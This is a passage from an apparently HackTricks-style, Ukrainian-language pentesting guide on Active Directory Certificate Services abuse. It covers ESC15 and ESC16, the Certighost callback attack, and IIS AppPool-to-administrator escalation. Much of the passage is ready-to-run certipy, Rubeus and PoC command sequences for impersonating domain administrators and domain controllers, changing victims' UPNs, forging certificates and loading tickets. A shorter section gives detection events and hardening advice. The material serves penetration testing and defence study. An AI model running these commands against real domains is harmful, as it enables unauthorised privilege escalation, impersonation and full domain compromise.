certipy find -username cccc@aaa.htb -password aaaaaa -dc-ip 10.0.0.100
```

#### <span class="translation-source-anchor" id="scenario-a-direct-impersonation-via-schannel"></span>Сценарій A: Пряма імітація особи через Schannel

**Крок 1: Запросіть сертифікат, додавши політику застосування «Client Authentication» і цільовий UPN.** Атакувальник `attacker@corp.local` націлюється на `administrator@corp.local` за допомогою шаблону V1 «WebServer» (який дозволяє заявнику самостійно вказати суб’єкт сертифіката).

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -upn 'administrator@corp.local' -sid 'S-1-5-21-...-500' \
    -application-policies 'Client Authentication'
```

- `-template 'WebServer'`: Вразливий шаблон V1 із параметром «Заявник указує суб’єкт».
- `-application-policies 'Client Authentication'`: Додає OID `1.3.6.1.5.5.7.3.2` до розширення Application Policies у CSR.
- `-upn 'administrator@corp.local'`: Установлює UPN у SAN для видавання себе за іншого користувача.

**Крок 2: Автентифікуйтеся через Schannel (LDAPS) за допомогою отриманого сертифіката.**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100' -ldap-shell
```

#### <span class="translation-source-anchor" id="scenario-b-pkinitkerberos-impersonation-via-enrollment-agent-abuse"></span>Сценарій B: Імітація через PKINIT/Kerberos зі зловживанням правами агента реєстрації

**Крок 1: Запросити сертифікат за шаблоном V1 (з параметром "Enrollee supplies subject"), додавши політику застосування "Certificate Request Agent".** Цей сертифікат потрібен зловмиснику (`attacker@corp.local`), щоб стати агентом реєстрації. UPN для власного облікового запису зловмисника тут не вказують, оскільки мета — отримати можливості агента.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -application-policies 'Certificate Request Agent'
```

- `-application-policies 'Certificate Request Agent'`: Додає OID `1.3.6.1.4.1.311.20.2.1`.

**Крок 2: Використайте сертифікат «агента», щоб запросити сертифікат від імені цільового привілейованого користувача.** Цей крок подібний до ESC3: сертифікат із кроку 1 використовується як сертифікат агента.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'User' \
    -pfx 'attacker.pfx' -on-behalf-of 'CORP\Administrator'
```

**Крок 3: Автентифікуйтеся як привілейований користувач за допомогою сертифіката «on-behalf-of».**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100'
```

## <span class="translation-source-anchor" id="security-extension-disabled-on-ca-globally-esc16"></span>Вимкнене розширення безпеки на рівні CA (глобально) — ESC16

### <span class="translation-source-anchor" id="explanation-17"></span>Пояснення

**ESC16 (підвищення привілеїв через відсутність розширення szOID_NTDS_CA_SECURITY_EXT)** означає, що розширення SID **szOID_NTDS_CA_SECURITY_EXT** вимкнене на рівні всього CA. Це ознака конфігурації, а не доказ того, що сертифікат дає змогу автентифікуватися від імені іншого облікового запису. Для видавання себе за інший обліковий запис також потрібні контроль над відповідними атрибутами облікового запису або зіставленням, шаблон, що дозволяє видачу сертифікатів для автентифікації клієнта, і спосіб зіставлення сертифіката, який приймає фактичний контролер домену або служба. KDC з установленими оновленнями в режимі Full Enforcement відхиляє сертифікати без розширення SID, якщо вони не мають іншого сильного зіставлення; наведена нижче процедура Kerberos, що використовує лише UPN, застосовна до старіших KDC або KDC у режимі сумісності, які досі приймають слабке зіставлення. Див. [рекомендації Microsoft щодо зіставлення сертифікатів і застосування відповідних вимог](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Докладніше про принцип роботи також можна прочитати в цій статті: https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-8"></span>Використання

Наведений нижче історичний приклад Kerberos, що використовує лише UPN, ґрунтується на [документації Certipy щодо ESC16](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc16-security-extension-disabled-on-ca-globally). Для нього потрібен KDC, який досі приймає отримане слабке зіставлення; `StrongCertificateBindingEnforcement=1` більше не є підтримуваним способом перевизначення після оновлення безпеки Windows від 9 вересня 2025 року.<sup>[[14]](#references)</sup>

Щоб визначити, чи є середовище Active Directory Certificate Services (AD CS) вразливим до **ESC16**

```bash
certipy find -u 'attacker@corp.local' -p '' -dc-ip 10.0.0.100 -stdout -vulnerable
```

**Крок 1: Прочитайте початковий UPN облікового запису жертви (необов’язково — для відновлення).**


```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -user 'victim' \
    read
```

**Крок 2: Змініть UPN облікового запису жертви на `sAMAccountName` цільового адміністратора.**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'administrator' \
    -user 'victim' update
```

**Крок 3: (За потреби) Отримайте облікові дані облікового запису «жертви» (наприклад, за допомогою Shadow Credentials).**

```shell
certipy shadow \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -account 'victim' \
    auto
```

**Крок 4: Запросіть сертифікат від імені користувача-«жертви» за шаблоном автентифікації клієнта, на використання якого обліковий запис має право (наприклад, "User"), у центрі сертифікації (CA), налаштованому з ESC16.** CA не додає розширення безпеки SID до виданого сертифіката, але самої його відсутності недостатньо для створення придатного до використання зіставлення для автентифікації. Задайте змінну середовища для кешу облікових даних Kerberos (команда оболонки):

```bash
export KRB5CCNAME=victim.ccache
```

Потім запросіть сертифікат:

```bash
certipy req \
    -k -dc-ip '10.0.0.100' \
    -target 'CA.CORP.LOCAL' -ca 'CORP-CA' \
    -template 'User'
```

**Крок 5: Поверніть обліковому запису «жертви» попереднє значення UPN.**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'victim@corp.local' \
    -user 'victim' update
```

**Крок 6: На старішому KDC або KDC у режимі сумісності, який приймає цю слабку прив’язку, автентифікуйтеся як цільовий адміністратор.**

```bash
certipy auth \
    -dc-ip '10.0.0.100' -pfx 'administrator.pfx' \
    -username 'administrator' -domain 'corp.local'
```

## <span class="translation-source-anchor" id="rogue-ldaplsa-chase-callback-identity-substitution-certighost--cve-2026-54121"></span>Підміна ідентичності через зловмисний LDAP/LSA-колбек під час пошуку (Certighost / CVE-2026-54121)

### <span class="translation-source-anchor" id="explanation-18"></span>Пояснення

**Certighost** використовує **механізм пошуку / зворотного виклику під час видачі сертифікатів AD CS**, у якому CA довіряє атрибутам запиту, наданим заявником, щоб визначити ідентичність, яку слід зазначити у виданому сертифікаті. У загальнодоступному PoC сформований запит містить:<sup>[[1]](#references)[[2]](#references)</sup>

- **`cdc`**: контрольований атакувальником хост/IP-адреса, до якого підключиться CA
- **`rmd`**: **DNS-ім’я цільового контролера домену**, за який потрібно себе видати

Якщо CA виконає цей пошук, він підключиться до атакувальника через **SMB/LSA (`445`)** і **LDAP (`389`)**. Атакувальник використовує **справжній обліковий запис комп’ютера** (зазвичай створений завдяки типовому **`ms-DS-MachineAccountQuota`**), щоб під час зворотного виклику автентифікація відбувалася від імені дійсного суб’єкта домену, але зловмисні служби натомість повертають атрибути ідентичності **цільового DC**:

- `sAMAccountName`
- `objectSid` / SID
- `dNSHostName`

Якщо CA **не пов’язує криптографічно повернуту ідентичність з автентифікованим суб’єктом зворотного виклику**, він може видати сертифікат для **контролера домену**, хоча сеанс було автентифіковано від імені контрольованого атакувальником облікового запису комп’ютера. Концептуально ця вразливість відрізняється від **Certifried**: замість зміни атрибутів AD, як-от `dNSHostName`, атакувальник **підміняє дані ідентичності під час визначення її через зворотний виклик CA**.<sup>[[2]](#references)</sup>

**Необхідні передумови:**

- **Облікові дані домену** з низькими привілеями
- Можливість **створити або повторно використати обліковий запис комп’ютера**
- Мережева доступність із **CA** до контрольованих атакувальником **портів `389` і `445`**
- Вразливий / невиправлений механізм обробки запитів CA (оновлення Microsoft від **14 липня 2026 року** додало **перевірку DC для `cdc`** та **порівняння визначених SID**)

Отриманий **`.pfx`** можна використати для **PKINIT**, отримавши **`.ccache`**, а в опублікованому сценарії PoC — також **NT-хеш цільового DC**. Зазвичай цього достатньо для **повної компрометації домену**.

### <span class="translation-source-anchor" id="abuse-9"></span>Експлуатація

Загальнодоступний PoC автоматизує весь ланцюжок:<sup>[[1]](#references)</sup>

1. Створити або повторно використати контрольований атакувальником **обліковий запис комп’ютера**.
2. Запустити **зловмисні служби LDAP і SMB/LSA**, що прослуховують `389` і `445`.
3. Надіслати запит на сертифікат, що містить контрольований атакувальником атрибут **`cdc`** і цільовий атрибут **`rmd`**.
4. Дозволити CA автентифікуватися на зловмисних службах від імені контрольованого облікового запису комп’ютера, але у відповідь на запити ідентичності повернути атрибути **цільового DC**.
5. Отримати підписаний CA **сертифікат DC**, а потім використати його для **PKINIT**.

```bash
sudo python3 certighost.py -d playground.local -u lowpriv -p 'Password1234' --dc-ip 192.168.1.10
```

Корисні прапорці запуску з PoC:

- `--listener <ip>`: явно виберіть IP-адресу зворотного з’єднання, яку оголошують у `cdc`
- `--computer-name <NAME$>`: повторно використати наявний обліковий запис комп’ютера замість створення нового

**Примітки щодо експлуатації:**

- Для PoC потрібні права **root**, оскільки він прив’язується до **привілейованих портів** `389` і `445`.
- Успішна експлуатація записує **DC `.pfx`** і **Kerberos `.ccache`** локально.
- Оскільки сертифікат зіставлено з обліковим записом **контролера домену**, подальші дії можуть включати **автентифікацію Kerberos за допомогою сертифіката**, **DCSync** і повторне використання отриманого **NT-хешу машинного облікового запису**.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="iis-apppool-machine-enrollment-to-same-host-administrator"></span>Від реєстрації комп’ютера через пул застосунків IIS до прав адміністратора на тому самому хості

Пул IIS, що працює від імені `ApplicationPoolIdentity` використовує **обліковий запис комп’ютера** свого хоста для вихідного доступу до мережевих ресурсів. Отже, виконання коду від імені `IIS AppPool\<POOL>` залишається з низькими привілеями в локальному токені, але може подати запит до AD CS, який CA автентифікує як `HOST$`; це зміна ідентичності для вихідних з’єднань, а не імітація токена чи локальне підвищення привілеїв у стилі Potato.<sup>[[19]](#references)[[20]](#references)</sup>

Для цього ланцюжка потрібні хост IIS, приєднаний до домену, корпоративний центр сертифікації (Enterprise CA), доступний через RPC, опублікований шаблон автентифікації комп’ютерів, на реєстрацію за яким комп’ютер має права, підтримка PKINIT і доступність KDC/SMB. Користувацький обліковий запис пулу змінює обліковий запис, від імені якого виконуються вихідні з’єднання, тому переконайтеся, що пул справді використовує `ApplicationPoolIdentity` перш ніж припускати `HOST$`.<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="attacker-controlled-key-enrollment"></span>Випуск сертифіката з ключем під контролем атакувальника

Згенеруйте пару ключів і CSR поза сервером IIS та збережіть приватний ключ. Надішліть **лише CSR** із скомпрометованого робочого процесу. [Certi-Bhai ASPX PoC](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx) створює екземпляр `CertificateAuthority.Request`, набори `CertificateTemplate:Machine`, виклики `ICertRequest::Submit`, і повертає виданий сертифікат. Використовуйте рядок конфігурації CA `CAHOST\CA-NAME`; звичайний `Machine` Шаблон формує subject на основі AD, тому дані subject/SAN, надані запитувачем, не потрібні.<sup>[[18]](#references)[[19]](#references)[[21]](#references)</sup>

Поєднайте повернений сертифікат із **відповідним збереженим ключем**. `certutil -MergePFX machine_cert.cer machine_cert.pfx` працює лише тоді, коли Windows уже може пов’язати сертифікат із доступним приватним ключем; для окремих файлів PEM явно створіть PKCS#12:<sup>[[19]](#references)[[23]](#references)</sup>

```bash
openssl pkcs12 -export -in machine_cert.cer -inkey machine_cert.key \
  -out machine_cert.pfx -name 'HOST$'
```

Використайте PFX для PKINIT і збережіть отриманий TGT комп’ютерного облікового запису у форматі base64, замість того щоб одразу його ін’єктувати:<sup>[[5]](#references)[[19]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:HOST$ /domain:DOMAIN /certificate:machine_cert.pfx `
  /password:PFX_PASSWORD /nowrap
```

### <span class="translation-source-anchor" id="s4u2self-plus-same-host-service-substitution"></span>S4U2Self і підміна сервісу на тому самому хості

S4U2Self дає сервісу змогу отримати квиток **для себе**, що містить дані авторизації іншого користувача. Використовуючи TGT комп’ютера, Rubeus може запросити такий квиток для привілейованого користувача, змінити назву сервісу в отриманому KRB-CRED на CIFS і завантажити квиток у сеанс. Це локальний примітив «делегування самому собі»: він не потребує S4U2Proxy або запису `msDS-AllowedToDelegateTo`.<sup>[[5]](#references)[[17]](#references)[[22]](#references)</sup>

```powershell
Rubeus.exe s4u /self /impersonateuser:Administrator `
  /altservice:cifs/HOST.DOMAIN /ticket:BASE64_MACHINE_TGT /ptt /nowrap

klist
dir \\HOST.DOMAIN\C$
```

Підмінений квиток придатний для використання лише службами, що працюють з **тим самим обліковим записом комп’ютера/ключем** (тут — CIFS на `HOST`). Його не можна повторно використовувати як квиток Administrator для інших комп’ютерів домену. Крім того, продемонстрований результат — це привілейований доступ до SMB/файлової системи від імені Administrator; для отримання локального процесу `NT AUTHORITY\SYSTEM` усе ще потрібен окремий крок віддаленого виконання.<sup>[[5]](#references)[[17]](#references)[[19]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-hardening"></span>Виявлення та посилення захисту

- На CA зіставляйте події Certification Services **4886** (запит отримано) і **4887** (сертифікат видано), щоб виявляти неочікувані запити до шаблону `Machine` від облікових записів серверів IIS.<sup>[[19]](#references)[[24]](#references)</sup>
- На контролерах домену подія **4768** містить поля сертифіката, коли використовується попередня автентифікація за сертифікатом; налаштуйте сповіщення про незвичні запити TGT через PKINIT для облікових записів вебсерверів. Відстежуйте подальші запити **4769**, пов’язані з привілейованою особою, від імені якої виконується дія, і тим самим хостом. Оскільки Rubeus `/altservice` переписує ім’я служби KRB-CRED на боці клієнта, не вимагайте, щоб ім’я служби в події 4769 на боці контролера домену було `cifs`.<sup>[[5]](#references)[[25]](#references)[[26]](#references)</sup>
- Шукайте випадки, коли `w3wp.exe` звертається до кінцевих точок RPC CA, неочікуване створення файлів ASPX, доступ до адміністративних спільних ресурсів із використанням автентифікації Kerberos і дії з витягання секретів. Де можливо, обмежте доступ рівня застосунків до RPC CA/KDC/SMB та скасуйте права комп’ютерів на реєстрацію сертифікатів або видаліть шаблони автентифікації машин, які не потрібні для роботи.<sup>[[19]](#references)</sup>

## <span class="translation-source-anchor" id="compromising-forests-with-certificates-explained-in-passive-voice"></span>Пояснення компрометації лісів за допомогою сертифікатів у пасивному стані

### <span class="translation-source-anchor" id="breaking-of-forest-trusts-by-compromised-cas"></span>Порушення довірчих відносин між лісами через скомпрометовані CA

Налаштування **реєстрації сертифікатів між лісами** є відносно простим. **Сертифікат кореневого CA** з лісу ресурсів **публікується в лісах облікових записів** адміністраторами, а сертифікати **корпоративного CA** з лісу ресурсів **додаються до контейнерів `NTAuthCertificates` і AIA в кожному лісі облікових записів**. Це означає, що **CA в лісі ресурсів отримує повний контроль** над усіма іншими лісами, для яких він керує PKI. Якщо цей CA буде **скомпрометований зловмисниками**, вони зможуть **підробити** сертифікати всіх користувачів як у лісі ресурсів, так і в лісах облікових записів, порушивши межу безпеки лісу.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enrollment-privileges-granted-to-foreign-principals"></span>Права на реєстрацію сертифікатів, надані зовнішнім суб’єктам безпеки

У середовищах із кількома лісами слід бути обережними з Enterprise CA, які **публікують шаблони сертифікатів**, що надають **Authenticated Users або зовнішнім суб’єктам безпеки** (користувачам/групам поза лісом, до якого належить Enterprise CA) **права на реєстрацію та редагування**.\
Під час автентифікації через довірчі відносини AD додає **SID Authenticated Users** до токена користувача. Отже, якщо в домені є Enterprise CA із шаблоном, який **надає Authenticated Users право на реєстрацію сертифікатів**, користувач з іншого лісу потенційно може **зареєструвати сертифікат за цим шаблоном**. Так само, якщо шаблон **явно надає зовнішньому суб’єкту безпеки право на реєстрацію сертифікатів**, це **створює зв’язок керування доступом між лісами**, завдяки якому суб’єкт безпеки з одного лісу може **зареєструвати сертифікат за шаблоном з іншого лісу**.

Обидва сценарії призводять до **збільшення поверхні атаки** між лісами. Зловмисник може використати налаштування шаблону сертифіката, щоб отримати додаткові привілеї в іншому домені.<sup>[[6]](#references)</sup>


## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Репозиторій PoC aniqfakhrul/CVE-2026-54121](https://github.com/aniqfakhrul/CVE-2026-54121)
- [2] [H0j3n — технічний аналіз Certighost](https://gist.github.com/H0j3n/a5ef2609b5f2944ac2390a191a534c26)
- [3] [Certify 2.0 — блог SpecterOps](https://specterops.io/blog/2025/08/11/certify-2-0/)
- [4] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [5] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)
- [6] [SpecterOps — Certified Pre-Owned: зловживання Active Directory Certificate Services](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)
- [7] [Oliver Lyak — Certipy 4.0: ESC9, ESC10, графічний інтерфейс BloodHound, нові методи автентифікації та подання запитів і багато іншого](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)
- [8] [SpecterOps — тіньові облікові дані: зловживання зіставленням облікових записів через довіру до ключів для захоплення облікового запису](https://specterops.io/blog/2021/06/17/shadow-credentials-abusing-key-trust-account-mapping-for-account-takeover/)
- [9] [CQure Academy — історія неправильного використання розширеного ключа](https://cqureacademy.com/blog/enhanced-key-usage)
- [10] [Compass Security — ретрансляція до AD Certificate Services через RPC](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/)
- [11] [hajo — ESC12: доступ до оболонки ADCS CA за допомогою YubiHSM](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm)
- [12] [SpecterOps — техніка зловживання ADCS ESC13](https://specterops.io/blog/2024/02/14/adcs-esc13-abuse-technique/)
- [13] [SpecterOps — техніка зловживання ADCS ESC14](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)
- [14] [Вікі Certipy — підвищення привілеїв (ESC1-ESC17)](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)
- [15] [TrustedSec — EKUwu: не просто ще одна техніка ESC для AD CS](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [16] [Furious5 — AD CS ESC16: неправильна конфігурація та її експлуатація](https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6)
- [17] [Charlie Clark — повернення до «Delegate 2 Thyself»](https://exploit.ph/revisiting-delegate-2-thyself.html)
- [18] [incredibleindishell/Certi-Bhai — PoC реєстрації сертифікатів AD CS через IIS](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx)
- [19] [Mannu Linux — підвищення привілеїв з IIS AppPool через кінцеву точку RPC AD CS](https://mannulinux.org/2026/08/Privilege-escalation-from-IIS-AppPool-to-NT-AuthoritySYSTEM-via-AD-CS-RPC-endpoint.html)
- [20] [Microsoft — ідентичності пулів застосунків](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities)
- [21] [Microsoft — ICertRequest::Submit](https://learn.microsoft.com/en-us/windows/win32/api/certcli/nf-certcli-icertrequest-submit)
- [22] [Відкриті специфікації Microsoft — S4U2self](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/02636893-7a1f-4357-af9a-b672e3e3de13)
- [23] [OpenSSL — команда pkcs12](https://docs.openssl.org/3.6/man1/openssl-pkcs12/)
- [24] [Microsoft — аудит служб сертифікації](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/audit-certification-services)
- [25] [Microsoft — подія 4768: запитано квиток автентифікації Kerberos](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4768)
- [26] [Microsoft — подія 4769: запитано квиток служби Kerberos](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4769)
- [27] [incredibleindishell/Certi-Bhai — набір інструментів PowerShell для експлуатації AD CS](https://github.com/incredibleindishell/Certi-Bhai)

{{#include ../../../banners/hacktricks-training.md}}
